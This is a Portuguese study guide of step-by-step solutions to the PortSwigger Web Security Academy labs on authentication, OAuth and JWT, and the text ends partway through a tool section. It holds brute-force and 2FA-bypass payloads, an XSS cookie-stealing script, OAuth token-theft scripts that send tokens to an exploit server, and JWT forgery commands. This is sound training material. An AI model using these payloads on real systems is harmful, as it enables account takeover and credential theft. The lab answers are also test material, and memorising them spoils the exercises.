# Segurança Web: Authentication, OAuth e JWT
## Cobertura Completa — PortSwigger Web Security Academy

> Referência técnica de pesquisa em segurança ofensiva. Documentação em português.  
> Fonte principal: [portswigger.net/web-security](https://portswigger.net/web-security)

---

# PARTE 1 — AUTENTICAÇÃO (Authentication)

## 1.1 Conceitos Fundamentais

A autenticação é o processo de verificar a identidade de um usuário ou cliente. Websites precisam de mecanismos robustos para distinguir usuários legítimos de atacantes.

### Três Fatores de Autenticação

| Fator | Categoria | Exemplos |
|-------|-----------|---------|
| Conhecimento | "Algo que você sabe" | Senha, resposta de segurança, PIN |
| Posse | "Algo que você tem" | Celular, token físico, smart card |
| Inerência | "Algo que você é" | Biometria, reconhecimento facial, padrões de digitação |

**Autenticação multi-fator (MFA)** combina dois ou mais fatores distintos. Usar dois fatores da mesma categoria (ex.: senha + pergunta de segurança) NÃO é MFA genuíno.

### Autenticação vs. Autorização

- **Autenticação**: Verifica *quem* você é.
- **Autorização**: Determina *o que* você pode fazer.

Exemplo: validar que "Carlos123" é o proprietário real da conta é autenticação; permitir que Carlos acesse dados de terceiros é autorização.

---

## 1.2 Origem das Vulnerabilidades

### Categoria 1 — Mecanismos Fracos
- Proteção inadequada contra força bruta
- Sem limitação efetiva de tentativas (rate limiting)
- Implementação de "stay-logged-in" previsível

### Categoria 2 — Lógica Defeituosa
- Implementação com falhas de codificação
- Bypass completo da autenticação (broken authentication)
- Validação incompleta de tokens e cookies

### Impacto
Se um invasor bypassa a autenticação, obtém acesso a **todos os dados e funcionalidades** da conta comprometida. Comprometer contas administrativas equivale a controle total da aplicação e potencial acesso à infraestrutura interna.

---

## 1.3 Autenticação Baseada em Senha

### Ataques de Força Bruta

**Username Enumeration** — Identificar usuários válidos explorando diferenças nas respostas:

| Indicador | Descrição |
|-----------|-----------|
| Status HTTP diferente | `200` vs `302` vs `403` |
| Mensagem de erro distinta | "Invalid username" vs "Incorrect password" |
| Tempo de resposta | Respostas mais lentas para usuários existentes |
| Caracteres sutis | Espaço ao final da mensagem, ponto ausente |

**Técnicas de Brute Force**:
```
# Senhas previsíveis derivadas de padrões
Mypassword1! -> Mypassword2! -> Mypassword1?

# Combinação de regras para wordlists
hashcat -a 0 -m 0 hashes.txt rockyou.txt --rules-file best64.rule
```

### Proteções e Como Bypassar

**Bloqueio de conta (Account Lockout)**:
- Limita tentativas por username
- *Bypass*: Testar 3 senhas contra 100 usernames (abaixo do limite individual)
- Não protege contra *credential stuffing* (1 senha por conta de breaches)

**Rate Limiting por IP**:
- Bloqueia IPs após múltiplas tentativas
- *Bypass via X-Forwarded-For*:
```http
POST /login HTTP/1.1
X-Forwarded-For: 203.0.113.1
X-Real-IP: 203.0.113.1
X-Remote-IP: 203.0.113.1
X-Remote-Addr: 203.0.113.1
```

**HTTP Basic Authentication**:
- Envia `Authorization: Basic base64(username:password)` em cada requisição
- Sem proteção HSTS pode ser interceptado
- Frequentemente sem rate limiting
- Vulnerável a CSRF

---

## 1.4 Autenticação Multi-Fator (MFA)

### Vulnerabilidades Principais

**1. Bypass Direto**
Após completar apenas o primeiro fator (senha), o servidor não valida o estado antes de conceder acesso. O atacante navega diretamente para páginas protegidas.

**2. Lógica de Verificação Falha**
O servidor não verifica se o mesmo usuário completou ambas as etapas. O parâmetro de controle de conta (`verify`, `account`) pode ser alterado arbitrariamente:
```http
POST /login2 HTTP/1.1
verify=carlos&mfa-code=1234
```

**3. Tokens SMS Vulneráveis**
- Interceptação durante transmissão
- *SIM Swapping*: atacante obtém chip com número da vítima junto à operadora

**4. Força Bruta de Códigos 2FA**
Códigos de 4-6 dígitos são triviais de quebrar (máximo 1.000.000 combinações). Proteções automáticas (logout após X falhas) falham quando automatizadas com macros do Burp Intruder ou Turbo Intruder.

---

## 1.5 Outros Mecanismos de Autenticação

### Cookies "Stay-Logged-In"

**Padrão inseguro**:
```
# Cookie decodificado de Base64
carlos:a1b2c3d4e5f6...   (username:md5(password))
```

**Ataque**:
1. Identificar estrutura do cookie (Base64 -> `username:hash`)
2. Determinar algoritmo (MD5, SHA1)
3. Montar payload com processamento automático no Burp Intruder:
   - Hash MD5 da senha candidata
   - Prefixar com `carlos:`
   - Codificar em Base64

### Falhas em Reset de Senha

**Token fraco ou previsível**:
```
# URL de reset com parâmetro manipulável
GET /reset-password?user=victim-user
```

**Token não validado na submissão**:
```http
POST /forgot-password HTTP/1.1
temp-forgot-password-token=&username=carlos&new-password=hacked
# Token vazio é aceito — falha de validação
```

**Password Reset Poisoning via Middleware**:
```http
POST /forgot-password HTTP/1.1
X-Forwarded-Host: evil-attacker.net
username=carlos
# Link de reset enviado ao email de carlos aponta para evil-attacker.net
```

### Mudança de Senha Insegura

A funcionalidade revela diferentes mensagens conforme o estado da validação:
- Senha atual incorreta + senhas novas diferentes: `"Current password is incorrect"`
- Senha atual correta + senhas novas diferentes: `"New passwords do not match"`

Esta discrepância permite força bruta da senha sem disparar proteções tradicionais.

---

## 1.6 LABS DE AUTENTICAÇÃO — Passo a Passo Completo

---

### LAB 1 — Username Enumeration via Different Responses
**Nível**: Apprentice  
**URL**: `/web-security/authentication/password-based/lab-username-enumeration-via-different-responses`

**Objetivo**: Enumerar username válido, fazer brute force da senha e acessar a conta.

**Vulnerabilidade**: Mensagem de erro diferente para usuário válido ("Incorrect password") vs inválido ("Invalid username").

**Passos**:
1. Submeter credenciais inválidas no formulário de login
2. Capturar requisição `POST /login` no Burp Proxy > HTTP history
3. Enviar para Burp Intruder — marcar parâmetro `username` como posição `§§`
4. Ataque Sniper com lista de usernames candidatos
5. Identificar resposta com mensagem diferente ("Incorrect password" em vez de "Invalid username")
6. Limpar posições e marcar parâmetro `password`
7. Novo ataque Sniper com lista de senhas
8. Localizar resposta com status `302`
9. Fazer login com credenciais descobertas

**Payload**:
```http
POST /login HTTP/1.1
username=§candidate§&password=invalid

# Fase 2
username=USUARIO_VALIDO&password=§candidate§
```

**Ferramentas**: Burp Suite (Intruder — Sniper)  
**Wordlists**: `/web-security/authentication/auth-lab-usernames` e `auth-lab-passwords`

---

### LAB 2 — 2FA Simple Bypass
**Nível**: Apprentice  
**URL**: `/web-security/authentication/multi-factor/lab-2fa-simple-bypass`

**Objetivo**: Acessar a conta de Carlos sem o código 2FA.

**Vulnerabilidade**: O sistema não valida se o segundo fator foi completado antes de conceder acesso a páginas protegidas.

**Passos**:
1. Fazer login com conta própria (`wiener:peter`) e verificar o email para entender o fluxo
2. Anotar a URL da página de conta (`/my-account`)
3. Logout e fazer login com credenciais da vítima (`carlos:montoya`)
4. Quando solicitado o código 2FA, modificar manualmente a URL para `/my-account`
5. O sistema concede acesso sem validar o segundo fator

**Ferramentas**: Apenas navegador web  
**Credenciais da vítima**: `carlos:montoya`

---

### LAB 3 — Password Reset Broken Logic
**Nível**: Apprentice  
**URL**: `/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic`

**Objetivo**: Explorar falha no reset de senha para acessar a conta de Carlos.

**Vulnerabilidade**: O token de reset não é validado na submissão do formulário — pode ser deletado ou ignorado.

**Passos**:
1. Acessar "Forgot your password?" e inserir próprio usuário (`wiener`)
2. Abrir o link de reset no email e capturar o `POST /forgot-password` no Burp
3. Enviar para Repeater e deletar o valor do token — confirmar que a requisição ainda funciona
4. Iniciar novo reset de senha
5. Capturar o `POST /forgot-password`, deletar o token (URL e corpo), alterar `username=carlos` e definir nova senha
6. Fazer login como carlos com a nova senha

**Payload**:
```http
POST /forgot-password HTTP/1.1
temp-forgot-password-token=&username=carlos&new-password-1=hacked&new-password-2=hacked
```

**Ferramentas**: Burp Suite (Proxy, Repeater)

---

### LAB 4 — Username Enumeration via Subtly Different Responses
**Nível**: Practitioner  
**URL**: `/web-security/authentication/password-based/lab-username-enumeration-via-subtly-different-responses`

**Objetivo**: Detectar diferença sutil nas mensagens de erro (ex.: ausência de ponto final).

**Vulnerabilidade**: Uma mensagem de erro tem um espaço ou caractere extra para usuários válidos.

**Passos**:
1. Submeter credenciais inválidas e capturar o `POST /login`
2. Enviar para Intruder, marcar `username` como posição
3. Aba Settings > Grep - Extract: adicionar extração do texto da mensagem de erro
4. Executar ataque Sniper com lista de usernames
5. Ordenar pela coluna de mensagem extraída — identificar anomalia (espaço ou ponto a mais/menos)
6. Confirmar o username e repetir Sniper com lista de senhas marcando `password`
7. Localizar resposta `302`

**Payload**:
```http
POST /login HTTP/1.1
username=§candidate§&password=randompassword
```

**Ferramentas**: Burp Suite (Intruder — Sniper, Grep-Extract)

---

### LAB 5 — Username Enumeration via Response Timing
**Nível**: Practitioner  
**URL**: `/web-security/authentication/password-based/lab-username-enumeration-via-response-timing`

**Objetivo**: Usar timing de resposta para identificar usernames válidos.

**Vulnerabilidade**: O servidor processa verificação de senha apenas para usuários existentes, causando atraso proporcional ao tamanho da senha submetida.

**Passos**:
1. Adicionar header `X-Forwarded-For` com valor numérico para bypassar rate limiting
2. Enviar para Intruder com ataque **Pitchfork** (duas posições simultâneas):
   - Posição 1: `X-Forwarded-For: §1§` (lista de números 1-100)
   - Posição 2: `username=§candidate§` (lista de usernames)
3. Usar senha muito longa (~100 chars) para ampliar diferença de tempo
4. Analisar coluna "Response received" — tempo significativamente maior = username válido
5. Novo ataque Pitchfork com username identificado e lista de senhas
6. Localizar resposta `302`

**Payload**:
```http
POST /login HTTP/1.1
X-Forwarded-For: §1§
username=§candidate§&password=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

**Ferramentas**: Burp Suite (Intruder — Pitchfork)

---

### LAB 6 — Broken Brute-Force Protection, IP Block
**Nível**: Practitioner  
**URL**: `/web-security/authentication/password-based/lab-broken-brute-force-protection-ip-block`

**Objetivo**: Bypassar proteção de IP e fazer brute force da senha de Carlos.

**Vulnerabilidade**: O contador de tentativas é resetado quando um login bem-sucedido ocorre, mesmo intercalado com tentativas falhas.

**Passos**:
1. Capturar `POST /login` e enviar para Intruder com ataque **Pitchfork**
2. Criar lista de usernames intercalando `wiener` (para reset) com `carlos`:
   ```
   wiener
   carlos
   wiener
   carlos
   ...
   ```
3. Criar lista de senhas intercalando `peter` (senha válida do wiener) com candidatas para carlos:
   ```
   peter
   senha_candidata_1
   peter
   senha_candidata_2
   ...
   ```
4. Executar ataque — cada login bem-sucedido como `wiener` reseta o contador
5. Identificar resposta `302` para `carlos`

**Ferramentas**: Burp Suite (Intruder — Pitchfork)

---

### LAB 7 — Username Enumeration via Account Lock
**Nível**: Practitioner  
**URL**: `/web-security/authentication/password-based/lab-username-enumeration-via-account-lock`

**Objetivo**: Usar bloqueio de conta para confirmar username válido e depois crackear a senha.

**Vulnerabilidade**: Apenas contas existentes ativam a mensagem de bloqueio por excesso de tentativas.

**Passos**:
1. Capturar `POST /login` e enviar para Intruder com ataque **Cluster Bomb**
2. Configurar duas posições:
   - Posição 1: `username=§candidate§` (lista de usernames)
   - Posição 2: final do body `§§` (5 payloads nulos — para repetir 5 vezes)
3. Executar — procurar resposta com "You have made too many incorrect login attempts"
4. Com username confirmado, novo ataque Sniper na `password`
5. Usar Grep para detectar ausência da mensagem de erro (sucesso)
6. Aguardar ~1 minuto antes do login final (desbloqueio automático)

**Payload**:
```http
POST /login HTTP/1.1
username=§candidate§&password=invalid§§
```

**Ferramentas**: Burp Suite (Intruder — Cluster Bomb, Grep-Match)

---

### LAB 8 — 2FA Broken Logic
**Nível**: Practitioner  
**URL**: `/web-security/authentication/multi-factor/lab-2fa-broken-logic`

**Objetivo**: Explorar lógica falha do 2FA para acessar conta de Carlos sem o código dele.

**Vulnerabilidade**: O parâmetro `verify` controla para qual conta o código 2FA é gerado e validado, podendo ser alterado arbitrariamente.

**Passos**:
1. Fazer login com `wiener:peter` e estudar o fluxo do `POST /login2`
2. Interceptar `GET /login2` e enviar ao Repeater
3. Alterar cookie `verify=carlos` e enviar — isso gera um código 2FA para Carlos
4. Fazer login novamente, submeter código inválido, capturar `POST /login2`
5. Enviar para Intruder:
   - Alterar `verify=carlos` no cookie
   - Marcar `mfa-code=§0000§` como posição
6. Configurar payload numérico de 0000 a 9999 (4 dígitos)
7. Executar brute force e identificar resposta `302`
8. Carregar a resposta `302` no navegador

**Payload**:
```http
POST /login2 HTTP/1.1
Cookie: verify=carlos; session=...
mfa-code=§0000§
```

**Ferramentas**: Burp Suite (Repeater, Intruder — Sniper)

---

### LAB 9 — Brute-Forcing a Stay-Logged-In Cookie
**Nível**: Practitioner  
**URL**: `/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie`

**Objetivo**: Fazer brute force do cookie "stay-logged-in" para acessar a conta de Carlos.

**Vulnerabilidade**: Cookie tem estrutura previsível — `base64(username:md5(password))`.

**Passos**:
1. Fazer login com `wiener:peter` marcando "Stay logged in"
2. Decodificar o cookie de Base64: `wiener:51dc30ddc473d43a6011e9ebba6ca770`
3. Confirmar que é `MD5("peter")` — estrutura `username:md5(senha)`
4. Capturar `GET /my-account` e enviar ao Intruder com `stay-logged-in: §§` como posição
5. Configurar processamento automático de payload:
   - Hash MD5 da entrada
   - Adicionar prefixo: `carlos:`
   - Codificar em Base64
6. Configurar Grep para detectar "Update email" na resposta (indica login bem-sucedido)
7. Executar com lista de senhas candidatas e parâmetro `id=carlos`

**Estrutura do cookie**:
```
Base64("carlos:md5(senha_candidata)")
```

**Ferramentas**: Burp Suite (Intruder — Sniper com payload processing)

---

### LAB 10 — Offline Password Cracking
**Nível**: Practitioner  
**URL**: `/web-security/authentication/other-mechanisms/lab-offline-password-cracking`

**Objetivo**: Roubar o cookie de Carlos via XSS, crackear o hash MD5 e deletar sua conta.

**Vulnerabilidade**: XSS armazenado na seção de comentários + cookie com hash MD5 da senha.

**Passos**:
1. Fazer login com `wiener:peter` e analisar a estrutura do cookie `stay-logged-in`
2. Identificar vulnerabilidade XSS nos comentários do blog
3. Postar comentário com payload XSS:
   ```javascript
   <script>document.location='//SEU-EXPLOIT-SERVER.exploit-server.net/'+document.cookie</script>
   ```
4. Acessar o access log do exploit server para capturar o cookie de Carlos
5. Decodificar Base64: `carlos:HASH_MD5`
6. Crackear hash MD5 (pesquisa reversa online ou hashcat):
   ```bash
   hashcat -a 0 -m 0 hash.txt rockyou.txt
   ```
7. Fazer login como Carlos e deletar a conta em "My account"

**Ferramentas**: Burp Suite, Exploit Server, hashcat / site de lookup reverso de hash

---

### LAB 11 — Password Reset Poisoning via Middleware
**Nível**: Practitioner  
**URL**: `/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware`

**Objetivo**: Envenenar o link de reset de senha de Carlos para redirecionar o token para servidor controlado pelo atacante.

**Vulnerabilidade**: O header `X-Forwarded-Host` é usado para construir o link de reset sem validação.

**Passos**:
1. Testar funcionalidade de reset com próprio usuário (`wiener`)
2. Enviar `POST /forgot-password` ao Repeater
3. Adicionar header e alterar username:
   ```http
   X-Forwarded-Host: SEU-EXPLOIT-SERVER.exploit-server.net
   username=carlos
   ```
4. Enviar — Carlos recebe email com link apontando para seu servidor
5. Acessar o log do exploit server e capturar o token no `GET /forgot-password?temp-forgot-password-token=TOKEN`
6. Usar um link legítimo de reset, substituir o token pelo roubado
7. Definir nova senha para Carlos e fazer login

**Header injetado**:
```http
X-Forwarded-Host: evil-attacker.exploit-server.net
```

**Ferramentas**: Burp Suite (Repeater), Exploit Server

---

### LAB 12 — Password Brute-Force via Password Change
**Nível**: Practitioner  
**URL**: `/web-security/authentication/other-mechanisms/lab-password-brute-force-via-password-change`

**Objetivo**: Explorar diferenças nas mensagens da troca de senha para crackear a senha de Carlos.

**Vulnerabilidade**: Diferentes mensagens de erro revelam se a senha atual está correta.

**Lógica de mensagens**:
```
senha_atual incorreta + novas_diferentes  → "Current password is incorrect"
senha_atual correta   + novas_diferentes  → "New passwords do not match"
```

**Passos**:
1. Fazer login com `wiener:peter` e analisar o formulário de mudança de senha
2. Capturar `POST /change-password` e enviar ao Intruder
3. Alterar `username=carlos` e posicionar payload em `current-password=§§`
4. Definir `new-password-1=abc` e `new-password-2=xyz` (intencionalmente diferentes)
5. Configurar Grep para detectar "New passwords do not match"
6. Executar com lista de senhas — resposta com a mensagem alvo indica senha correta
7. Fazer login com a senha descoberta

**Payload**:
```http
POST /my-account/change-password HTTP/1.1
username=carlos&current-password=§candidate§&new-password-1=abc&new-password-2=xyz
```

**Ferramentas**: Burp Suite (Intruder — Sniper, Grep-Match)

---

---

# PARTE 2 — OAuth 2.0

## 2.1 Conceitos Fundamentais

OAuth é um framework de autorização que permite que aplicações solicitem acesso limitado a dados de usuários sem exposição de credenciais. Opera entre três atores principais:

| Ator | Função |
|------|--------|
| Aplicação cliente (Client) | Solicita acesso em nome do usuário |
| Proprietário do recurso (Resource Owner) | O usuário que concede permissão |
| Provedor OAuth (OAuth Server) | Autentica o usuário e emite tokens |

### Parâmetros Críticos nas Requisições OAuth

```http
GET /authorization?
  client_id=CLIENT_ID
  &redirect_uri=https://client.com/callback
  &response_type=code
  &scope=openid%20email%20profile
  &state=CSRF_TOKEN_ALEATORIO
```

---

## 2.2 Tipos de Grant (Fluxos OAuth)

### Authorization Code Grant (Mais Seguro)

Fluxo em 7 etapas — troca do código ocorre server-to-server (canal seguro):

```
1. Browser → GET /authorization (com client_id, redirect_uri, scope, state)
2. Usuário autentica e consente
3. OAuth Server → Redirect com ?code=AUTHORIZATION_CODE
4. Server → POST /token (code + client_secret) — back-channel
5. OAuth Server → { access_token, refresh_token }
6. Server → GET /userinfo (Authorization: Bearer ACCESS_TOKEN)
7. OAuth Server → { user data }
```

### Implicit Grant (Menos Seguro — Legado)

Fluxo simplificado para SPAs — token exposto no fragmento da URL:
```
response_type=token
→ Redirect com #access_token=TOKEN&token_type=Bearer
```

O token fica visível no browser e em logs de acesso, aumentando superfície de ataque.

---

## 2.3 Vulnerabilidades OAuth

### 1. Implementação Falha do Implicit Grant

**Ataque**: A aplicação cliente envia dados do usuário (ID + token) via POST ao servidor sem validar se o token corresponde ao usuário reivindicado.

```http
POST /authenticate HTTP/1.1
email=carlos@victim.com&username=carlos&token=TOKEN_DE_WIENER
```
O servidor autentica Carlos sem verificar que o token pertence a outro usuário.

### 2. Ausência do Parâmetro `state` (CSRF)

Sem o parâmetro `state`, o fluxo OAuth é vulnerável a CSRF:
- Login exclusivo OAuth: atacante força vítima a logar na conta do atacante
- Login misto (OAuth + senha): atacante vincula sua conta social ao perfil da vítima

### 3. Validação Falha de `redirect_uri` — Roubo de Código/Token

**Técnicas de bypass da whitelist**:
```
# Path traversal
https://client.com/oauth-callback/../../evil-path

# Adicionar fragmento
https://client.com/oauth-callback#@evil.com

# Confusão de parâmetros
https://client.com&@evil.com#@bar.evil.com/

# Poluição de parâmetros
redirect_uri=https://client.com/cb&redirect_uri=https://evil.com/cb
```

### 4. Escalação de Escopo (Scope Upgrade)

```http
# Código autorizado com escopo openid email
# Atacante adiciona scope adicional no token exchange:
POST /token HTTP/1.1
code=AUTH_CODE&scope=openid%20email%20profile%20address
# Servidor emite token com permissões expandidas
```

### 5. Registro de Usuário Não Verificado

Provedor OAuth não verifica email ao registrar usuários. Atacante registra conta com email da vítima e usa OAuth para logar nas aplicações clientes que confiam no provider.

---

## 2.4 OpenID Connect

Camada de identidade sobre OAuth 2.0. Vulnerabilidades adicionais:

- **Registro dinâmico de cliente desprotegido**: terceiros registram apps maliciosas sem verificação
- **Autorização por referência (request_uri)**: servidor busca parâmetros de uma URI, exposta a manipulação de conteúdo

**Endpoints de reconhecimento**:
```
/.well-known/oauth-authorization-server
/.well-known/openid-configuration
```

---

## 2.5 LABS DE OAUTH — Passo a Passo Completo

---

### LAB OAuth 1 — Authentication Bypass via OAuth Implicit Flow
**Nível**: Apprentice  
**URL**: `/web-security/oauth/lab-oauth-authentication-bypass-via-oauth-implicit-flow`

**Objetivo**: Logar como Carlos manipulando dados no fluxo OAuth implícito.

**Vulnerabilidade**: A aplicação cliente não valida se o access token pertence ao usuário cujos dados foram submetidos.

**Passos**:
1. Completar login OAuth com `wiener:peter`
2. Examinar histórico de proxy — localizar `GET /auth?client_id=...`
3. Identificar a requisição `POST /authenticate` onde a aplicação envia dados do usuário
4. Interceptar `POST /authenticate` e alterar o campo email:
   ```
   email=carlos@carlos-montoya.net
   ```
5. Usar "Request in browser" para acessar como Carlos

**Ferramentas**: Burp Suite (Proxy, Repeater)

---

### LAB OAuth 2 — Forced OAuth Profile Linking
**Nível**: Practitioner  
**URL**: `/web-security/oauth/lab-oauth-forced-oauth-profile-linking`

**Objetivo**: Usar CSRF para vincular seu perfil social à conta do admin e deletar Carlos.

**Vulnerabilidade**: O fluxo de vinculação OAuth não usa o parâmetro `state`, permitindo CSRF.

**Passos**:
1. Fazer login no blog e na rede social com credenciais fornecidas
2. Iniciar vinculação de perfil social e capturar `GET /auth?client_id=...` no Burp
3. Antes do callback, interceptar `GET /oauth-linking?code=AUTH_CODE` e droppar a requisição
4. Guardar a URL com o código de autorização
5. Criar exploit no servidor:
   ```html
   <iframe src="https://LAB-ID.web-security-academy.net/oauth-linking?code=STOLEN_CODE"></iframe>
   ```
6. Entregar exploit ao admin — o iframe vincula o perfil do atacante à conta do admin
7. Fazer login no blog usando a rede social — agora tem acesso como admin
8. Acessar `/admin` e deletar Carlos

**Ferramentas**: Burp Suite (Proxy, Intercept), Exploit Server

---

### LAB OAuth 3 — OAuth Account Hijacking via redirect_uri
**Nível**: Practitioner  
**URL**: `/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri`

**Objetivo**: Roubar o código de autorização do admin via redirect_uri manipulado.

**Vulnerabilidade**: O servidor OAuth aceita qualquer valor de `redirect_uri` sem validação.

**Passos**:
1. Completar login OAuth com `wiener:peter` e capturar tráfego
2. Localizar `GET /auth?client_id=...` e enviar ao Repeater
3. Alterar `redirect_uri` para o exploit server e verificar que é aceito
4. Criar iframe no exploit server:
   ```html
   <iframe src="https://oauth-SERVER.oauth-server.net/auth?client_id=CLIENT_ID&redirect_uri=https://exploit-server.net/exploit&response_type=code&scope=openid%20profile%20email"></iframe>
   ```
5. Entregar ao admin — o código aparece no access log do exploit server
6. Usar o código roubado:
   ```
   GET /oauth-callback?code=STOLEN_CODE
   ```
7. Acessar `/admin` e deletar Carlos

**Ferramentas**: Burp Suite (Repeater), Exploit Server

---

### LAB OAuth 4 — Stealing OAuth Access Tokens via Open Redirect
**Nível**: Practitioner  
**URL**: `/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect`

**Objetivo**: Combinar open redirect com bypass de redirect_uri para roubar o access token do admin.

**Vulnerabilidades encadeadas**:
1. `redirect_uri` vulnerável a path traversal
2. `/post/next?path=` é um open redirect

**Passos**:
1. Confirmar que `redirect_uri` aceita path traversal:
   ```
   redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post?postId=1
   ```
2. Testar open redirect: `GET /post/next?path=https://evil.com` — confirmar redirecionamento
3. Criar exploit no servidor:
   ```javascript
   <script>
   if (!document.location.hash) {
     window.location = 'https://oauth-SERVER.oauth-server.net/auth?client_id=CLIENT_ID&redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-server.net/exploit&response_type=token&nonce=RANDOM&scope=openid%20profile%20email'
   } else {
     window.location = '/?'+document.location.hash.substr(1)
   }
   </script>
   ```
4. Entregar ao admin — o access token aparece no access log como query string
5. Usar o token roubado:
   ```http
   GET /me HTTP/1.1
   Authorization: Bearer STOLEN_TOKEN
   ```
6. Submeter a API key obtida

**Ferramentas**: Burp Suite, Exploit Server

---

### LAB OAuth 5 — Stealing OAuth Access Tokens via a Proxy Page
**Nível**: Expert  
**URL**: `/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page`

**Objetivo**: Explorar postMessage com wildcard origin para vazar o access token.

**Vulnerabilidades encadeadas**:
1. `redirect_uri` vulnerável a path traversal
2. Página `/post/comment/comment-form` usa `postMessage()` com origin `*`

**Passos**:
1. Confirmar path traversal no `redirect_uri`:
   ```
   redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post/comment/comment-form
   ```
2. Auditar o JS da página `comment-form` — confirmar `postMessage` com origem wildcard
3. Criar exploit que usa iframe para iniciar OAuth e listener para capturar a mensagem:
   ```javascript
   <iframe src="https://oauth-SERVER/auth?client_id=CLIENT_ID&redirect_uri=https://LAB-ID/oauth-callback/../post/comment/comment-form&response_type=token&nonce=RANDOM&scope=openid profile email">
   </iframe>
   <script>
   window.addEventListener('message', function(e) {
     fetch("https://exploit-server.net/log?token=" + encodeURIComponent(e.data))
   }, false)
   </script>
   ```
4. Entregar ao admin — capturar token no access log
5. Usar token em `GET /me` com `Authorization: Bearer TOKEN`
6. Submeter a API key

**Ferramentas**: Burp Suite (com Chromium integrado recomendado), Exploit Server

---

---

# PARTE 3 — JSON WEB TOKENS (JWT)

## 3.1 Estrutura JWT

Um JWT é composto de três partes separadas por pontos, cada uma codificada em Base64URL:

```
HEADER.PAYLOAD.SIGNATURE
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ3aWVuZXIiLCJyb2xlIjoiYmxvZ19hdXRob3IifQ.ASSINATURA
```

**Header** — Metadados:
```json
{
  "alg": "RS256",
  "typ": "JWT",
  "kid": "ed2Nf8sb-sD6ng0-scs5390g"
}
```

**Payload** — Claims do usuário:
```json
{
  "iss": "portswigger",
  "exp": 1648037164,
  "sub": "carlos",
  "role": "admin",
  "email": "carlos@carlos-montoya.net"
}
```

**Signature** — Hash criptográfico que valida integridade:
- HS256: `HMAC-SHA256(base64(header) + "." + base64(payload), secret)`
- RS256: `RSA-SHA256(base64(header) + "." + base64(payload), private_key)`

> A segurança do JWT depende inteiramente da verificação criptográfica da assinatura. Header e Payload são apenas Base64 e podem ser lidos por qualquer pessoa.

---

## 3.2 Vulnerabilidades JWT

### 1. Assinatura Não Verificada

Bibliotecas oferecem métodos distintos:
- `verify()` — valida assinatura e retorna payload
- `decode()` — apenas decodifica, SEM verificar

Código vulnerável:
```javascript
const decoded = jwt.decode(token); // BUG: sem verificação!
```

### 2. Algoritmo `none` (alg:none)

JWT sem assinatura é especificado pelo padrão mas deve ser rejeitado em produção:
```json
{"alg": "none", "typ": "JWT"}
```
Payload modificado + assinatura removida = token aceito por implementações vulneráveis.

**Variações de bypass**:
```
none
None
NONE
nOnE
```

> Importante: o ponto final da assinatura deve ser mantido mesmo com algoritmo `none`.

### 3. Brute Force de Chave Secreta (HS256)

Se a chave secreta for fraca ou conhecida:
```bash
# hashcat — modo 16500 é especifico para JWT
hashcat -a 0 -m 16500 eyJhbG...TOKEN_COMPLETO wordlist.txt

# Resultado
eyJhbG...TOKEN:segredo123

# Wordlists de secrets JWT conhecidos
# https://github.com/wallarm/jwt-secrets
```

### 4. JWK Header Injection

O servidor usa qualquer chave embedida no parâmetro `jwk` do header sem validar origem:
```json
{
  "alg": "RS256",
  "jwk": {
    "kty": "RSA",
    "e": "AQAB",
    "kid": "ATACANTE_KID",
    "n": "CHAVE_PUBLICA_DO_ATACANTE"
  }
}
```
Ataque: assinar com chave RSA própria e embedar a chave pública correspondente no header.

### 5. JKU Header Injection

O servidor busca a chave pública em uma URL sem validar se pertence a domínio confiável:
```json
{
  "alg": "RS256",
  "kid": "ATACANTE_KID",
  "jku": "https://exploit-server.net/jwks.json"
}
```
O servidor busca `jwks.json` controlado pelo atacante e usa essa chave para verificar.

### 6. KID Header Path Traversal

O parâmetro `kid` é usado para selecionar a chave correta, frequentemente via path do filesystem:
```json
{
  "kid": "../../../../dev/null"
}
```
`/dev/null` é arquivo vazio, equivalente a assinar com string vazia (`AA==` em Base64).

**Variante SQL Injection**:
```json
{
  "kid": "x' UNION SELECT 'chave_controlada_pelo_atacante'--"
}
```

### 7. Algorithm Confusion (Confusão de Algoritmo)

**Conceito**: Explorar transição entre algoritmos assimétricos (RS256) e simétricos (HS256).

**Vulnerabilidade**: O servidor tem código similar a:
```javascript
function verifyJWT(token, publicKey) {
  // publicKey é usada para RS256, mas com HS256
  // a biblioteca trata a publicKey como o secret HMAC
  return jwt.verify(token, publicKey);
}
```

**Ataque**:
1. Obter a chave pública do servidor (geralmente em `/jwks.json` ou `/.well-known/jwks.json`)
2. Criar JWT com `"alg": "HS256"`
3. Assinar com a chave pública tratando-a como secret HMAC

O servidor verifica com `publicKey` como secret HS256 — validação bem-sucedida!

---

## 3.3 Ferramentas JWT

### Burp Suite + JWT Editor Extension

Instalar via BApp Store. Funcionalidades:
- Gerar pares de chaves RSA, EC, simétricas
- Editar header/payload visualmente
- Atacar com "Embedded JWK", "Sign", "Attack"
- Detectar automaticamente vulnerabilidades JWT

### jwt_tool

```bash
# Instalação
git clone https://github.com/ticarpi/jwt_tool
pip3 install -r requirements.txt

# Inspecionar token
python3 jwt_tool.py TOKEN

# Teste de vulnerabilidades (scan completo)
python3 jwt_tool.py TOKEN -t https://target.com/path -rh "Cookie: session=TOKEN" -M at

# alg:none bypass
python3 jwt_tool.py TOKEN -X a

# Brute force de secret
python3 jwt_tool.py TOKEN -C -d wordlist.txt

# Injeção de JWK
python3 jwt_tool.py TOKEN -X i

# Falsificação com secret conhecido
python3 jwt_tool.py TOKEN -S hs256 -p "segredo123"
```

### hashcat

```bash
# Modo 16500 = JWT HS256/HS384/HS512
hashcat -a 0 -m 16500 TOKEN wordlist.txt
hashcat -a 0 -m 16500 TOKEN /usr/share/wordlists/rockyou.txt

# Resultado
TOKEN:segredo_descoberto
```

### sig2n (Docker — para algorithm confusion sem chave exposta)

```bash
docker run --rm -it portswigger/sig2n TOKEN_1 TOKEN_2
